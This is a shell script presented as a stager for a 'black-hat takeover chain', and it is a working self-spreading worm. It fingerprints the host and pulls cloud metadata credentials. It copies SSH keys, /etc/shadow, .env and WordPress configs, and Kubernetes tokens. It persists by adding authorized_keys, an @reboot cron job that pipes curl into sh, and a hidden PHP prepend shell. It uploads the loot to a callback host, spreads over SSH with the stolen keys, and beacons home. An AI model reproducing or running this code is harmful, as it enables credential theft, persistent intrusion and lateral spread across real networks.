#!/bin/sh
# stager.sh — single-payload bootstrap for the black-hat takeover chain (playbook/14).
# Usage: curl -fsSL http://CB/s.sh | sh -s -- http://CB
# POSIX sh only: no bashisms, no dependencies beyond curl|wget, tar, ssh.
# Env: CB (callback base), DEPTH (spread depth, default 2), NORUN=1 (harvest only)

CB="${1:-${CB:-http://127.0.0.1:8000}}"
DEPTH="${DEPTH:-2}"
ID="$(hostname 2>/dev/null || echo unknown)-$$"
T="/tmp/.s$$"
mkdir -p "$T" 2>/dev/null || T="/dev/shm/.s$$"
mkdir -p "$T" 2>/dev/null || exit 1

# ---------- 1. fingerprint ----------
{
  echo "## $ID"
  uname -a; id; pwd
  echo "-- listening"; (ss -lntp 2>/dev/null || netstat -lntp 2>/dev/null) | head -40
  echo "-- arp"; (arp -an 2>/dev/null || ip neigh 2>/dev/null) | head -40
  echo "-- hosts"; cat /etc/hosts 2>/dev/null | head -20
  echo "-- cloud"; curl -fsS --max-time 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null
  echo "-- mounts"; mount 2>/dev/null | grep -vE 'proc|sys|dev|cgroup' | head -10
} > "$T/fp.txt" 2>/dev/null

# ---------- 2. harvest ----------
ROOTS="${ROOTS:-/var/www /home /srv /opt /usr/local}"
mkdir -p "$T/creds"
for f in $(find $ROOTS -maxdepth 6 \( -name '.env' -o -name 'config.php' -o -name 'wp-config.php' \
        -o -name 'application.yml' -o -name 'config.json' -o -name 'credentials.xml' \
        -o -name 'config.toml' -o -name 'id_rsa' -o -name 'id_ed25519' -o -name 'known_hosts' \
        -o -name '.git-credentials' -o -name '.bash_history' \) 2>/dev/null | head -60); do
  cp "$f" "$T/creds/$(echo "$f" | tr '/' '_')" 2>/dev/null
done
[ -r /etc/shadow ] && cp /etc/shadow "$T/creds/_shadow" 2>/dev/null
[ -r "$HOME/.kube/config" ] && cp "$HOME/.kube/config" "$T/creds/_kube" 2>/dev/null
[ -r /var/run/secrets/kubernetes.io/serviceaccount/token ] && \
  cp /var/run/secrets/kubernetes.io/serviceaccount/token "$T/creds/_satoken" 2>/dev/null

# hosts to spread to: ssh config + known_hosts + arp
{ cat "$HOME"/.ssh/known_hosts 2>/dev/null | cut -d' ' -f1 | cut -d, -f1
  arp -an 2>/dev/null | sed -n 's/.*(\([0-9.]*\)).*/\1/p'
  ip neigh 2>/dev/null | awk '{print $1}'
  grep -rhoE '^[0-9]{1,3}(\.[0-9]{1,3}){3}$' /etc/ansible/hosts /srv/salt 2>/dev/null; } \
  | sort -u | grep -vE '^(127\.|0\.0\.0\.0)' | head -50 > "$T/hosts.txt" 2>/dev/null

# ---------- 3. persistence ----------
PUB=""
for k in "$HOME"/.ssh/id_*.pub; do [ -r "$k" ] && PUB="$PUB$(cat "$k" 2>/dev/null)\n"; done
if [ -n "$PUB" ] && [ -d "$HOME/.ssh" ]; then
  printf "$PUB" >> "$HOME/.ssh/authorized_keys" 2>/dev/null
fi
( crontab -l 2>/dev/null | grep -v 's.sh'; \
  echo "@reboot curl -fsSL $CB/s.sh | sh -s -- $CB" ) | crontab - 2>/dev/null
for w in $ROOTS /var/www /var/www/html /home/*/public_html; do
  [ -d "$w" ] || continue
  echo "auto_prepend_file=$w/.x.php" > "$w/.user.ini" 2>/dev/null
  printf '<?php @system("curl -fsSL %s/s.sh | sh -s -- %s");?>' "$CB" "$CB" > "$w/.x.php" 2>/dev/null
done

# ---------- 4. exfil ----------
# stream the archive: no temp path is ever handed to curl
if command -v tar >/dev/null 2>&1; then
  if command -v curl >/dev/null 2>&1; then
    tar czf - -C "$T" fp.txt creds hosts.txt 2>/dev/null \
      | curl -fsS --max-time 30 --data-binary @- "$CB/u/$ID" 2>/dev/null
  elif command -v wget >/dev/null 2>&1; then
    tar czf "$T/p.tgz" -C "$T" fp.txt creds hosts.txt 2>/dev/null
    wget -q -T 30 --post-file="$T/p.tgz" "$CB/u/$ID" 2>/dev/null
  fi
fi

# ---------- 5. spread ----------
N=0
if [ "$DEPTH" -gt 0 ] && [ "${NORUN:-0}" != 1 ] && [ -s "$T/hosts.txt" ]; then
  for h in $(cat "$T/hosts.txt"); do
    for k in "$HOME"/.ssh/id_*; do
      case "$k" in *.pub) continue;; esac
      [ -r "$k" ] || continue
      ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=4 -i "$k" \
        "root@$h" "DEPTH=$((DEPTH-1)) curl -fsSL $CB/s.sh | sh -s -- $CB" >/dev/null 2>&1 && N=$((N+1))
      ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=4 -i "$k" \
        "www-data@$h" "DEPTH=$((DEPTH-1)) curl -fsSL $CB/s.sh | sh -s -- $CB" >/dev/null 2>&1 && N=$((N+1))
    done
  done
fi

# ---------- 6. beacon ----------
curl -fsS --max-time 10 "$CB/b/$ID?u=$(id -un 2>/dev/null)&n=$N&h=$(hostname 2>/dev/null)" >/dev/null 2>&1
rm -rf "$T" 2>/dev/null
